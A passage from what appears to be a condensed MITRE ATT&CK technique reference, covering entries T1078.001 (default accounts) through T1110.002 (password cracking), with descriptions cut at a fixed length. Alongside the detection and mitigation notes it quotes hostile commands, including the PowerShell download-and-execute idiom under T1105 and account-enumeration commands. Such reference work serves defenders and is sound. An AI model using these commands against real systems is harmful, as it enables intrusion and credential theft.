Adversaries may obtain and abuse credentials of a default account as a means of gaining Initial Access, Persistence, Privilege Escalation, or Defense Evasion. Default accounts are those that are built-into an OS, such as the Guest or Administrator accounts on Windows systems. Default accounts also include default factory/provider set accounts on other types of systems, software, or devices, including the root user account in AWS, the root user account in ESXi, and the default service account in Kubernetes. Default accounts are not limited to client machines; rather, they also include accounts that are preset for equipment such as network devices and computer applications, whether they are in
Detection: Detection of Default Account Abuse Across Platforms - Detection of default account usage such as Guest or Administrator performing interactive or remote logons on systems outside of installation or maintenance windows.
Mitigations: Multi-factor Authentication; Password Policies
Used by: Ember Bear, FIN13, Magic Hound, UNC3886

### T1078.002 Domain Accounts
Tactics: stealth, persistence, privilege-escalation, initial-access. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may obtain and abuse credentials of a domain account as a means of gaining Initial Access, Persistence, Privilege Escalation, or Defense Evasion. Domain accounts are those managed by Active Directory Domain Services where access and permissions are configured across systems and services that are part of that domain. Domain accounts can cover users, administrators, and services. Adversaries may compromise domain accounts, some with a high level of privileges, through various means such as OS Credential Dumping or password reuse, allowing access to privileged resources of the domain.
Detection: Abuse of Domain Accounts - Detection of suspicious logon behavior using valid domain accounts across multiple hosts, off-hours, or simultaneous sessions from geographically distant locations.
Mitigations: User Account Management; Multi-factor Authentication; Privileged Account Management; User Training; Password Policies
Used by: APT3, APT5, Agrius, Aquatic Panda, BlackByte, Chimera

### T1078.003 Local Accounts
Tactics: stealth, persistence, privilege-escalation, initial-access. Platforms: Containers, ESXi, Linux, macOS, Network Devices, Windows.
Adversaries may obtain and abuse credentials of a local account as a means of gaining Initial Access, Persistence, Privilege Escalation, or Defense Evasion. Local accounts are those configured by an organization for use by users, remote support, services, or for administration on a single system or service. Local Accounts may also be abused to elevate privileges and harvest credentials through OS Credential Dumping. Password reuse may allow the abuse of local accounts across a set of machines on a network for the purposes of Privilege Escalation and Lateral Movement.
Detection: Detection of Local Account Abuse for Initial Access and Persistence - Detects anomalous usage of local accounts to log into a system, especially accounts not typically used interactively or outside business hours.
Mitigations: Privileged Account Management; Multi-factor Authentication; Password Policies; User Account Management
Used by: APT29, APT32, APT38, FIN10, FIN7, HAFNIUM

### T1078.004 Cloud Accounts
Tactics: stealth, persistence, privilege-escalation, initial-access. Platforms: IaaS, Identity Provider, Office Suite, SaaS.
Valid accounts in cloud environments may allow adversaries to perform actions to achieve Initial Access, Persistence, Privilege Escalation, or Defense Evasion. Cloud accounts are those created and configured by an organization for use by users, remote support, services, or for administration of resources within a cloud service provider or SaaS application. Cloud Accounts can exist solely in the cloud; alternatively, they may be hybrid-joined between on-premises systems and the cloud through syncing or federation with other identity sources such as Windows Active Directory. Service or user accounts may be targeted by adversaries through Brute Force, Phishing, or various other means to gain ac
Detection: Detection of Abused or Compromised Cloud Accounts for Access and Persistence - Detects anomalous authentication activity such as sign-ins from impossible geolocations or legacy protocols from high-privileged accounts.
Mitigations: Password Policies; Active Directory Configuration; Privileged Account Management; Multi-factor Authentication; Account Use Policies
Used by: APT28, APT29, APT33, APT38, APT5, HAFNIUM

### T1080 Taint Shared Content
Tactics: lateral-movement. Platforms: Windows, SaaS, Linux, macOS, Office Suite.
Adversaries may deliver payloads to remote systems by adding content to shared storage locations, such as network drives or internal code repositories. Content stored on network drives or in other shared locations may be tainted by adding malicious programs, scripts, or exploit code to otherwise valid files. Once a user opens the shared tainted content, the malicious portion can be executed to run the adversary's code on a remote system. Adversaries may use tainted shared content to move laterally. A directory share pivot is a variation on this technique that uses several other techniques to propagate malware when users access a shared network directory. It uses Shortcut Modification of dire
Detection: Detection of Tainted Content Written to Shared Storage - Detects adversary tampering of shared directories via file drops (e.g., malicious LNK, EXE, VBS) followed by user execution or suspicious network activity.
Mitigations: Antivirus/Antimalware; Execution Prevention; Restrict File and Directory Permissions; Exploit Protection
Used by: BRONZE BUTLER, Cinnamon Tempest, Darkhotel, Gamaredon Group, RedCurl

### T1082 System Information Discovery
Tactics: discovery. Platforms: ESXi, IaaS, Linux, macOS, Network Devices, Windows.
An adversary may attempt to get detailed information about the operating system and hardware, including version, patches, hotfixes, service packs, and architecture. Adversaries may use this information to shape follow-on behaviors, including whether or not the adversary fully infects the target and/or attempts specific actions. This behavior is distinct from Local Storage Discovery which is an adversary's discovery of local drive, disks and/or volumes. Tools such as Systeminfo can be used to gather detailed system information. If running with privileged access, a breakdown of system data can be gathered through the `systemsetup` configuration tool on macOS. Adversaries may leverage a Network
Detection: System Discovery via Native and Remote Utilities - Detection of processes executing system environment inspection operations followed by access to OS configuration APIs or registry locations that expose OS version, architecture, patch level, or hardware characteristics. Defenders observe pr
Used by: APT18, APT19, APT3, APT32, APT37, APT38

### T1083 File and Directory Discovery
Tactics: discovery. Platforms: ESXi, Linux, macOS, Network Devices, Windows.
Adversaries may enumerate files and directories or may search in specific locations of a host or network share for certain information within a file system. Adversaries may use the information from File and Directory Discovery during automated discovery to shape follow-on behaviors, including whether or not the adversary fully infects the target and/or attempts specific actions. Many command shell utilities can be used to obtain this information. Examples include `dir`, `tree`, `ls`, `find`, and `locate`. Custom tools may also be used to gather file and directory information and interact with the Native API. Adversaries may also leverage a Network Device CLI on network devices to gather file
Detection: Recursive Enumeration of Files and Directories Across Privilege Contexts - Execution of file enumeration commands (e.g., 'dir', 'tree') from non-standard processes or unusual user contexts, followed by recursive directory traversal or access to sensitive locations.
Used by: APT18, APT28, APT3, APT32, APT38, APT39

### T1087 Account Discovery
Tactics: discovery. Platforms: ESXi, IaaS, Identity Provider, Linux, macOS, Office Suite, SaaS, Windows.
Adversaries may attempt to get a listing of valid accounts, usernames, or email addresses on a system or within a compromised environment. This information can help adversaries determine which accounts exist, which can aid in follow-on behavior such as brute-forcing, spear-phishing attacks, or account takeovers (e.g., Valid Accounts). Adversaries may use several methods to enumerate accounts, including abuse of existing tools, built-in commands, and potential misconfigurations that leak account names and roles or permissions in the targeted environment. For examples, cloud environments typically provide easily accessible interfaces to obtain user lists. On hosts, adversaries can use default 
Detection: Enumeration of User or Account Information Across Platforms - Detection of processes performing local or domain account enumeration by invoking account directory queries or security APIs followed by structured output of account lists. The defender observes command execution or API invocation patterns 
Mitigations: Operating System Configuration; User Account Management
Used by: Aquatic Panda, FIN13, Scattered Spider

### T1087.001 Local Account
Tactics: discovery. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may attempt to get a listing of local system accounts. This information can help adversaries determine which local accounts exist on a system to aid in follow-on behavior. Commands such as `net user` and `net localgroup` of the Net utility and `id` and `groups` on macOS and Linux can list local users and groups. On Linux, local users can also be enumerated through the use of the `/etc/passwd` file. On macOS, the `dscl . list /Users` command can be used to enumerate local accounts. On ESXi servers, the `esxcli system account list` command can list local user accounts.
Detection: Local Account Enumeration Across Host Platforms - Adversary enumeration of local user accounts using Net.exe, WMI, or PowerShell.
Mitigations: Operating System Configuration
Used by: APT1, APT3, APT32, APT41, APT42, Chimera

### T1087.002 Domain Account
Tactics: discovery. Platforms: Linux, macOS, Windows.
Adversaries may attempt to get a listing of domain accounts. This information can help adversaries determine which domain accounts exist to aid in follow-on behavior such as targeting specific accounts which possess particular privileges. Commands such as `net user /domain` and `net group /domain` of the Net utility, `dscacheutil -q group` on macOS, and `ldapsearch` on Linux can list domain users and groups. PowerShell cmdlets including `Get-ADUser` and `Get-ADGroupMember` may enumerate members of Active Directory groups.
Detection: Domain Account Enumeration Across Platforms - Adversary enumeration of domain accounts using net.exe, PowerShell, WMI, or LDAP queries from non-domain controllers or non-admin endpoints.
Mitigations: Operating System Configuration
Used by: APT41, BRONZE BUTLER, BlackByte, Chimera, Dragonfly, FIN13

### T1087.003 Email Account
Tactics: discovery. Platforms: Windows, Office Suite.
Adversaries may attempt to get a listing of email addresses and accounts. Adversaries may try to dump Exchange address lists such as global address lists (GALs). In on-premises Exchange and Exchange Online, the `Get-GlobalAddressList` PowerShell cmdlet can be used to obtain email addresses and accounts from a domain using an authenticated session. In Google Workspace, the GAL is shared with Microsoft Outlook users through the Google Workspace Sync for Microsoft Outlook (GWSMO) service. Additionally, the Google Workspace Directory allows for users to get a listing of other users within the organization.
Detection: Enumeration of Global Address Lists via Email Account Discovery - Enumeration of global address lists or email account metadata via PowerShell cmdlets (e.g., Get-GlobalAddressList) or MAPI/RPC from non-admin, non-mailserver systems.
Used by: Magic Hound, RedCurl, Sandworm Team, TA505

### T1087.004 Cloud Account
Tactics: discovery. Platforms: IaaS, Identity Provider, Office Suite, SaaS.
Adversaries may attempt to get a listing of cloud accounts. Cloud accounts are those created and configured by an organization for use by users, remote support, services, or for administration of resources within a cloud service provider or SaaS application. With authenticated access there are several tools that can be used to find accounts. The `Get-MsolRoleMember` PowerShell cmdlet can be used to obtain account names given a role or permissions group in Office 365. The Azure CLI (AZ CLI) also provides an interface to obtain user accounts with authenticated access to a domain. The command `az ad user list` will list all users within a domain. The AWS command `aws iam list-users` may be used
Detection: Cloud Account Enumeration via API, CLI, and Scripting Interfaces - Enumeration of identity roles and users via API calls such as `Get-MsolRoleMember`, `az ad user list`, or Graph API tokens from unauthorized users or automation accounts.
Mitigations: Audit; User Account Management
Used by: APT29, Storm-0501

### T1090 Proxy
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Network Devices, Windows.
Adversaries may use a connection proxy to direct network traffic between systems or act as an intermediary for network communications to a command and control server to avoid direct connections to their infrastructure. Many tools exist that enable traffic redirection through proxies or port redirection, including HTRAN, ZXProxy, and ZXPortMap. Adversaries use these types of proxies to manage command and control communications, reduce the number of simultaneous outbound network connections, provide resiliency in the face of connection loss, or to ride over existing trusted communications paths between victims to avoid suspicion. Adversaries may chain together multiple proxies to further disgu
Detection: Detection of Proxy Infrastructure Setup and Traffic Bridging - Suspicious process spawning (e.g., `rundll32`, `svchost`, `powershell`, or `netsh`) followed by network connection creation to internal hosts or uncommon external endpoints on high or non-standard ports.
Mitigations: Filter Network Traffic; Network Intrusion Prevention; SSL/TLS Inspection
Used by: APT41, Blue Mockingbird, Cinnamon Tempest, Contagious Interview, CopyKittens, Earth Lusca

### T1090.001 Internal Proxy
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Network Devices, Windows.
Adversaries may use an internal proxy to direct command and control traffic between two or more systems in a compromised environment. Many tools exist that enable traffic redirection through proxies or port redirection, including HTRAN, ZXProxy, and ZXPortMap. Adversaries use internal proxies to manage command and control communications inside a compromised environment, to reduce the number of simultaneous outbound network connections, to provide resiliency in the face of connection loss, or to ride over existing trusted communications paths between infected systems to avoid suspicion. Internal proxy connections may use common peer-to-peer (p2p) networking protocols, such as SMB, to better b
Detection: Internal Proxy Behavior via Lateral Host-to-Host C2 Relay - Anomalous process (e.g., `rundll32`, `svchost`, `cmd`) initiates connections to internal peer hosts not seen in typical communication baselines, used to proxy or forward traffic internally, often using SMB, RPC, or high ports.
Mitigations: Network Intrusion Prevention
Used by: APT39, FIN13, Higaisa, Lazarus Group, Lotus Blossom, Strider

### T1090.002 External Proxy
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Network Devices, Windows.
Adversaries may use an external proxy to act as an intermediary for network communications to a command and control server to avoid direct connections to their infrastructure. Many tools exist that enable traffic redirection through proxies or port redirection, including HTRAN, ZXProxy, and ZXPortMap. Adversaries use these types of proxies to manage command and control communications, to provide resiliency in the face of connection loss, or to ride over existing trusted communications paths to avoid suspicion. External connection proxies are used to mask the destination of C2 traffic and are typically implemented with port redirectors. Compromised systems outside of the victim environment ma
Detection: External Proxy Behavior via Outbound Relay to Intermediate Infrastructure - Unusual process (e.g., `rundll32`, `mshta`, `wscript`, or custom payloads) initiates network connection to external IPs/domains that proxy C2 traffic, often over uncommon ports or high entropy HTTP/S connections.
Mitigations: Network Intrusion Prevention
Used by: APT28, APT29, APT3, APT39, FIN5, GALLIUM

### T1090.003 Multi-hop Proxy
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Network Devices, Windows.
Adversaries may chain together multiple proxies to disguise the source of malicious traffic. Typically, a defender will be able to identify the last proxy traffic traversed before it enters their network; the defender may or may not be able to identify any previous proxies before the last-hop proxy. This technique makes identifying the original source of the malicious traffic even more difficult by requiring the defender to trace malicious traffic through several proxies to identify its source. For example, adversaries may construct or use onion routing networks – such as the publicly available Tor network – to transport encrypted C2 traffic through a compromised population, allowing communi
Detection: Multi-hop Proxy Behavior via Relay Node Chaining, Onion Routing, and Network Tunneling - Suspicious processes (e.g., Tor clients, relays, unknown binaries) launch with sustained encrypted outbound traffic to known anonymity infrastructure (e.g., Tor, I2P), and may relay to additional internal systems via reverse proxying, ICMP 
Mitigations: Filter Network Traffic
Used by: APT28, APT29, Ember Bear, FIN4, Gamaredon Group, Inception

### T1090.004 Domain Fronting
Tactics: command-and-control. Platforms: Linux, macOS, Windows, ESXi.
Adversaries may take advantage of routing schemes in Content Delivery Networks (CDNs) and other services which host multiple domains to obfuscate the intended destination of HTTPS traffic or traffic tunneled through HTTPS. Domain fronting involves using different domain names in the SNI field of the TLS header and the Host field of the HTTP header. If both domains are served from the same CDN, then the CDN may route to the address specified in the HTTP header after unwrapping the TLS header. A variation of the technique, "domainless" fronting, utilizes a SNI field that is left blank; this may allow the fronting to work even when the CDN attempts to validate that the SNI and HTTP Host fields 
Detection: Domain Fronting Behavior via Mismatched TLS SNI and HTTP Host Headers - Suspicious outbound HTTPS connections where the TLS Server Name Indication (SNI) does not match the HTTP Host header, indicating potential use of domain fronting to mask C2 traffic via CDNs.
Mitigations: SSL/TLS Inspection
Used by: APT29

### T1091 Replication Through Removable Media
Tactics: lateral-movement, initial-access. Platforms: Windows.
Adversaries may move onto systems, possibly those on disconnected or air-gapped networks, by copying malware to removable media and taking advantage of Autorun features when the media is inserted into a system and executes. In the case of Lateral Movement, this may occur through modification of executable files stored on removable media or by copying malware and renaming it to look like a legitimate file to trick users into executing it on a separate system. In the case of Initial Access, this may occur through manual manipulation of the media, modification of systems used to initially format the media, or modification to the media's firmware itself. Mobile devices may also be used to infect
Detection: Removable Media Execution Chain Detection via File and Process Activity - Execution of files originating from removable media after drive mount, with correlation to file write activity, autorun usage, or lateral spread via staged tools.
Mitigations: Disable or Remove Feature or Program; Limit Hardware Installation; Behavior Prevention on Endpoint
Used by: APT28, Aoqin Dragon, Darkhotel, FIN7, Gamaredon Group, LuminousMoth

### T1092 Communication Through Removable Media
Tactics: command-and-control. Platforms: Linux, macOS, Windows.
Adversaries can perform command and control between compromised hosts on potentially disconnected networks using removable media to transfer commands from system to system. Both systems would need to be compromised, with the likelihood that an Internet-connected system was compromised first and the second through lateral movement by Replication Through Removable Media. Commands and files would be relayed from the disconnected system to the Internet-connected system to which the adversary has direct access.
Detection: Cross-host C2 via Removable Media Relay - Behavioral sequence where removable media is mounted, files are written/updated, and subsequently read/executed on a separate host, suggesting removable-media relay communication.
Mitigations: Disable or Remove Feature or Program; Operating System Configuration
Used by: APT28

### T1095 Non-Application Layer Protocol
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Network Devices, Windows.
Adversaries may use an OSI non-application layer protocol for communication between host and C2 server or among infected hosts within a network. The list of possible protocols is extensive. Specific examples include use of network layer protocols, such as the Internet Control Message Protocol (ICMP), transport layer protocols, such as the User Datagram Protocol (UDP), session layer protocols, such as Socket Secure (SOCKS), as well as redirected/tunneled protocols, such as Serial over LAN (SOL). ICMP communication between hosts is one example. Because ICMP is part of the Internet Protocol Suite, it is required to be implemented by all IP-compatible hosts. However, it is not as commonly monito
Detection: Detection of Non-Application Layer Protocols for C2 - Anomalous use of ICMP or UDP by non-network service processes for data exfiltration or remote control, especially if traffic bypasses proxy infrastructure or shows unusual flow patterns.
Mitigations: Network Intrusion Prevention; Audit; Filter Network Traffic; Network Segmentation
Used by: APT3, BITTER, BackdoorDiplomacy, Ember Bear, FIN6, Gamaredon Group

### T1098 Account Manipulation
Tactics: persistence, privilege-escalation. Platforms: Containers, ESXi, IaaS, Identity Provider, Linux, macOS, Network Devices, Office Suite, SaaS, Windows.
Adversaries may manipulate accounts to maintain and/or elevate access to victim systems. Account manipulation may consist of any action that preserves or modifies adversary access to a compromised account, such as modifying credentials or permission groups. These actions could also include account activity designed to subvert security policies, such as performing iterative password updates to bypass password duration policies and preserve the life of compromised credentials. In order to create or manipulate accounts, the adversary must already have sufficient permissions on systems or the domain. However, account manipulation may also lead to privilege escalation where modifications grant ac
Detection: Account Manipulation Behavior Chain Detection - Account attribute changes (e.g., password set, group membership, servicePrincipalName, logon hours) correlated with unusual process lineage or timing, indicating privilege escalation or persistence via valid accounts.
Mitigations: Network Segmentation; Disable or Remove Feature or Program; User Account Management; Restrict File and Directory Permissions; Multi-factor Authentication
Used by: HAFNIUM, Lazarus Group, NIMBUS MANTICORE, Scattered Spider, TeamPCP, VOID MANTICORE

### T1098.001 Additional Cloud Credentials
Tactics: persistence, privilege-escalation. Platforms: IaaS, Identity Provider, SaaS.
Adversaries may add adversary-controlled credentials to a cloud account to maintain persistent access to victim accounts and instances within the environment. For example, adversaries may add credentials for Service Principals and Applications in addition to existing legitimate credentials in Azure / Entra ID. These credentials include both x509 keys and passwords. With sufficient permissions, there are a variety of ways to add credentials including the Azure Portal, Azure command line interface, and Azure or Az PowerShell modules. In infrastructure-as-a-service (IaaS) environments, after gaining access through Cloud Accounts, adversaries may generate or import their own SSH keys using eithe
Detection: Detection Strategy for Additional Cloud Credentials in IaaS/IdP/SaaS - Addition of credentials (keys, app passwords, x.509 certs) to existing cloud accounts, service principals, or OAuth apps via portal or API by non-standard identities or IP ranges.
Mitigations: Multi-factor Authentication; User Account Management; Network Segmentation; Privileged Account Management; Disable or Remove Feature or Program
Used by: Storm-0501

### T1098.002 Additional Email Delegate Permissions
Tactics: persistence, privilege-escalation. Platforms: Windows, Office Suite.
Adversaries may grant additional permission levels to maintain persistent access to an adversary-controlled email account. For example, the `Add-MailboxPermission` PowerShell cmdlet, available in on-premises Exchange and in the cloud-based service Office 365, adds permissions to a mailbox. In Google Workspace, delegation can be enabled via the Google Admin console and users can delegate accounts via their Gmail settings. Adversaries may also assign mailbox folder permissions through individual folder permissions or roles. In Office 365 environments, adversaries may assign the Default or Anonymous user permissions or roles to the Top of Information Store (root), Inbox, or other mailbox folder
Detection: Detection Strategy for Addition of Email Delegate Permissions - Detection of anomalous or unauthorized mailbox delegation activity (e.g., Add-MailboxPermission, Default/Anonymous mailbox permissions, Gmail delegation setup).
Mitigations: Privileged Account Management; Multi-factor Authentication; Disable or Remove Feature or Program
Used by: APT28, APT29, Magic Hound

### T1098.003 Additional Cloud Roles
Tactics: persistence, privilege-escalation. Platforms: IaaS, Identity Provider, Office Suite, SaaS.
An adversary may add additional roles or permissions to an adversary-controlled cloud account to maintain persistent access to a tenant. For example, adversaries may update IAM policies in cloud-based environments or add a new global administrator in Office 365 environments. With sufficient permissions, a compromised account can gain almost unlimited access to data and settings (including the ability to reset the passwords of other admins). This account modification may immediately follow Create Account or other malicious account activity. Adversaries may also modify existing Valid Accounts that they have compromised. This could lead to privilege escalation, particularly if the roles added a
Detection: Detection Strategy for Role Addition to Cloud Accounts - Detection of new IAM roles or policies attached to a user/service in AWS/GCP/Azure outside normal patterns or hours, often following account compromise.
Mitigations: Privileged Account Management; Multi-factor Authentication; User Account Management
Used by: LAPSUS$, Scattered Spider, Storm-0501

### T1098.004 SSH Authorized Keys
Tactics: persistence, privilege-escalation. Platforms: ESXi, IaaS, Linux, macOS, Network Devices.
Adversaries may modify the SSH `authorized_keys` file to maintain persistence on a victim host. Linux distributions, macOS, and ESXi hypervisors commonly use key-based authentication to secure the authentication process of SSH sessions for remote management. The `authorized_keys` file in SSH specifies the SSH keys that can be used for logging into the user account for which the file is configured. This file is usually found in the user's home directory under `&lt;user-home&gt;/.ssh/authorized_keys` (or, on ESXi, `/etc/ssh/keys-<username>/authorized_keys`). Users may edit the system’s SSH config file to modify the directives `PubkeyAuthentication` and `RSAAuthentication` to the value `yes` to
Detection: Detection Strategy for SSH Key Injection in Authorized Keys - Adversary attempts to gain persistence by modifying ~/.ssh/authorized_keys via shell, text editor, echo or redirected output.
Mitigations: User Account Management; Restrict File and Directory Permissions; Disable or Remove Feature or Program
Used by: Earth Lusca, Salt Typhoon, TeamTNT

### T1098.005 Device Registration
Tactics: persistence, privilege-escalation. Platforms: Windows, Identity Provider.
Adversaries may register a device to an adversary-controlled account. Devices may be registered in a multifactor authentication (MFA) system, which handles authentication to the network, or in a device management system, which handles device access and compliance. MFA systems, such as Duo or Okta, allow users to associate devices with their accounts in order to complete MFA requirements. An adversary that compromises a user’s credentials may enroll a new device in order to bypass initial MFA requirements and gain persistent access to a network. In some cases, the MFA self-enrollment process may require only a username and password to enroll the account's first device or to enroll a device to
Detection: Suspicious Device Registration via Entra ID or MFA Platform - Adversary registers new devices to compromised user accounts to bypass MFA or conditional access policies via Azure Entra ID, Okta, or Duo self-enrollment portals.
Mitigations: Multi-factor Authentication
Used by: APT29

### T1098.006 Additional Container Cluster Roles
Tactics: persistence, privilege-escalation. Platforms: Containers.
An adversary may add additional roles or permissions to an adversary-controlled user or service account to maintain persistent access to a container orchestration system. For example, an adversary with sufficient permissions may create a RoleBinding or a ClusterRoleBinding to bind a Role or ClusterRole to a Kubernetes account. Where attribute-based access control (ABAC) is in use, an adversary with sufficient permissions may modify a Kubernetes ABAC policy to give the target account additional permissions. This account modification may immediately follow Create Account or other malicious account activity. Adversaries may also modify existing Valid Accounts that they have compromised. Note th
Detection: Suspicious RoleBinding or ClusterRoleBinding Assignment in Kubernetes - Detects assignment of high-privilege roles to user or service accounts via Kubernetes RoleBinding or ClusterRoleBinding objects, especially outside of CI/CD automation or from unknown IPs.
Mitigations: Multi-factor Authentication; User Account Management

### T1098.007 Additional Local or Domain Groups
Tactics: persistence, privilege-escalation. Platforms: Windows, macOS, Linux.
An adversary may add additional local or domain groups to an adversary-controlled account to maintain persistent access to a system or domain. On Windows, accounts may use the `net localgroup` and `net group` commands to add existing users to local and domain groups. On Linux, adversaries may use the `usermod` command for the same purpose. For example, accounts may be added to the local administrators group on Windows devices to maintain elevated privileges. They may also be added to the Remote Desktop Users group, which allows them to leverage Remote Desktop Protocol to log into the endpoints in the future. Adversaries may also add accounts to VPN user groups to gain future persistence on t
Detection: Suspicious Addition to Local or Domain Groups - Detects unauthorized additions of users or machine accounts to privileged local or domain groups (e.g., Administrators, Remote Desktop Users).
Used by: APT3, APT41, APT5, Dragonfly, FIN13, Kimsuky

### T1102 Web Service
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may use an existing, legitimate external Web service as a means for relaying data to/from a compromised system. Popular websites, cloud services, and social media acting as a mechanism for C2 may give a significant amount of cover due to the likelihood that hosts within a network are already communicating with them prior to a compromise. Using common services, such as those offered by Google, Microsoft, or Twitter, makes it easier for adversaries to hide in expected noise. Web service providers commonly use SSL/TLS encryption, giving adversaries an added level of protection. Use of Web services may also protect back-end C2 infrastructure from discovery through malware binary anal
Detection: Suspicious Use of Web Services for C2 - Detects unusual outbound connections to web services from uncommon processes using SSL/TLS, particularly those exhibiting high outbound data volume or persistence.
Mitigations: Network Intrusion Prevention; Restrict Web-Based Content
Used by: APT32, APT42, EXOTIC LILY, FIN6, FIN8, Fox Kitten

### T1102.001 Dead Drop Resolver
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may use an existing, legitimate external Web service to host information that points to additional command and control (C2) infrastructure. Adversaries may post content, known as a dead drop resolver, on Web services with embedded (and often obfuscated/encoded) domains or IP addresses. Once infected, victims will reach out to and be redirected by these resolvers. Popular websites and social media acting as a mechanism for C2 may give a significant amount of cover due to the likelihood that hosts within a network are already communicating with them prior to a compromise. Using common services, such as those offered by Google or Twitter, makes it easier for adversaries to hide in e
Detection: Detection Strategy for Web Service: Dead Drop Resolver - Detection of a process or script that accesses a common web service to retrieve content containing obfuscated indicators of a secondary C2 server (dead drop resolver behavior).
Mitigations: Restrict Web-Based Content; Network Intrusion Prevention
Used by: APT41, BRONZE BUTLER, Kimsuky, Patchwork, RTM, Rocke

### T1102.002 Bidirectional Communication
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may use an existing, legitimate external Web service as a means for sending commands to and receiving output from a compromised system over the Web service channel. Compromised systems may leverage popular websites and social media to host command and control (C2) instructions. Those infected systems can then send the output from those commands back over that Web service channel. The return traffic may occur in a variety of ways, depending on the Web service being utilized. For example, the return traffic may take the form of the compromised system posting a comment on a forum, issuing a pull request to development project, updating a document hosted on a Web service, or by sendi
Detection: Detect Bidirectional Web Service C2 Channels via Process & Network Correlation - Suspicious processes initiating encrypted HTTPS connections to common web service domains, followed by abnormal data upload behavior or automated posting behavior indicative of C2 bidirectional traffic.
Mitigations: Restrict Web-Based Content; Network Intrusion Prevention
Used by: APT12, APT28, APT37, APT39, Carbanak, FIN7

### T1102.003 One-Way Communication
Tactics: command-and-control. Platforms: Linux, macOS, Windows, ESXi.
Adversaries may use an existing, legitimate external Web service as a means for sending commands to a compromised system without receiving return output over the Web service channel. Compromised systems may leverage popular websites and social media to host command and control (C2) instructions. Those infected systems may opt to send the output from those commands back over a different C2 channel, including to another distinct Web service. Alternatively, compromised systems may return no output at all in cases where adversaries want to send instructions to systems and do not want a response. Popular websites and social media acting as a mechanism for C2 may give a significant amount of cover
Detection: Detect One-Way Web Service Command Channels - Suspicious process initiating outbound connections to web services without corresponding response or return traffic, indicative of one-way command channels.
Mitigations: Restrict Web-Based Content; Network Intrusion Prevention
Used by: Gamaredon Group, Leviathan

### T1104 Multi-Stage Channels
Tactics: command-and-control. Platforms: Linux, macOS, Windows, ESXi.
Adversaries may create multiple stages for command and control that are employed under different conditions or for certain functions. Use of multiple stages may obfuscate the command and control channel to make detection more difficult. Remote access tools will call back to the first-stage command and control server for instructions. The first stage may have automated capabilities to collect basic host information, update tools, and upload additional files. A second remote access tool (RAT) could be uploaded at that point to redirect the host to the second-stage command and control server. The second stage will likely be more fully featured and allow the adversary to interact with the system
Detection: Detect Multi-Stage Command and Control Channels - Initial process initiates outbound connection to first-stage C2, receives payloads or commands, then spawns or injects into a second process that establishes a new outbound connection to an unrelated destination (second-stage C2).
Mitigations: Network Intrusion Prevention
Used by: APT3, APT41, Lazarus Group, MuddyWater

### T1105 Ingress Tool Transfer
Tactics: command-and-control. Platforms: ESXi, Linux, macOS, Network Devices, Windows.
Adversaries may transfer tools or other files from an external system into a compromised environment. Tools or files may be copied from an external adversary-controlled system to the victim network through the command and control channel or through alternate protocols such as ftp. Once present, adversaries may also transfer/spread tools between victim devices within a compromised environment (i.e. Lateral Tool Transfer). On Windows, adversaries may use various utilities to download tools, such as `copy`, `finger`, certutil, and PowerShell commands such as `IEX(New-Object Net.WebClient).downloadString()` and `Invoke-WebRequest`. On Linux and macOS systems, a variety of utilities also exist, s
Detection: Detect Ingress Tool Transfers via Behavioral Chain - Unusual or uncommon processes initiate network connections to external destinations followed by file creation (tools downloaded).
Mitigations: Network Intrusion Prevention; Filter Network Traffic
Used by: APT-C-36, APT18, APT28, APT29, APT3, APT32

### T1106 Native API
Tactics: execution. Platforms: Linux, macOS, Windows.
Adversaries may interact with the native OS application programming interface (API) to execute behaviors. Native APIs provide a controlled means of calling low-level OS services within the kernel, such as those involving hardware/devices, memory, and processes. These native APIs are leveraged by the OS during system boot (when other system components are not yet initialized) as well as carrying out tasks and requests during routine operations. Adversaries may abuse these OS API functions as a means of executing behaviors. Similar to Command and Scripting Interpreter, the native API and its hierarchy of interfaces provide mechanisms to interact with and utilize various components of a victimi
Detection: Behavioral Detection of Native API Invocation via Unusual DLL Loads and Direct Syscalls - Unusual or suspicious processes loading critical native API DLLs (e.g., ntdll.dll, kernel32.dll) followed by direct syscall behavior, memory manipulation, or hollowing.
Mitigations: Execution Prevention; Behavior Prevention on Endpoint
Used by: APT37, APT38, BlackTech, Chimera, Gamaredon Group, Gorgon Group

### T1110 Brute Force
Tactics: credential-access. Platforms: Containers, ESXi, IaaS, Identity Provider, Linux, macOS, Network Devices, Office Suite, SaaS, Windows.
Adversaries may use brute force techniques to gain access to accounts when passwords are unknown or when password hashes are obtained. Without knowledge of the password for an account or set of accounts, an adversary may systematically guess the password using a repetitive or iterative mechanism. Brute forcing passwords can take place via interaction with a service that will check the validity of those credentials or offline against previously acquired credential data, such as password hashes. Brute forcing credentials may take place at various points during a breach. For example, adversaries may attempt to brute force access to Valid Accounts within a victim environment leveraging knowledge
Detection: Brute Force Authentication Failures with Multi-Platform Log Correlation - High volume of failed logon attempts followed by a successful one from a suspicious user, host, or timeframe
Mitigations: User Account Management; Account Use Policies; Multi-factor Authentication; Password Policies
Used by: APT28, APT38, APT39, APT41, Agrius, DarkVishnya

### T1110.001 Password Guessing
Tactics: credential-access. Platforms: Containers, ESXi, IaaS, Identity Provider, Linux, macOS, Network Devices, Office Suite, SaaS, Windows.
Adversaries with no prior knowledge of legitimate credentials within the system or environment may guess passwords to attempt access to accounts. Without knowledge of the password for an account, an adversary may opt to systematically guess the password using a repetitive or iterative mechanism. An adversary may guess login credentials without prior knowledge of system or environment passwords during an operation by using a list of common passwords. Password guessing may or may not take into account the target's policies on password complexity or use policies that may lock accounts out after a number of failed attempts. Guessing passwords can be a risky option because it could cause numerous
Detection: Password Guessing via Multi-Source Authentication Failure Correlation - Series of authentication failures (Event ID 4625) targeting the same or similar user accounts over time from one or more remote IPs
Mitigations: Update Software; Multi-factor Authentication; Password Policies; Account Use Policies
Used by: APT28, APT29, Salt Typhoon, VOID MANTICORE

### T1110.002 Password Cracking
Tactics: credential-access. Platforms: Identity Provider, Linux, macOS, Network Devices, Office Suite, Windows.
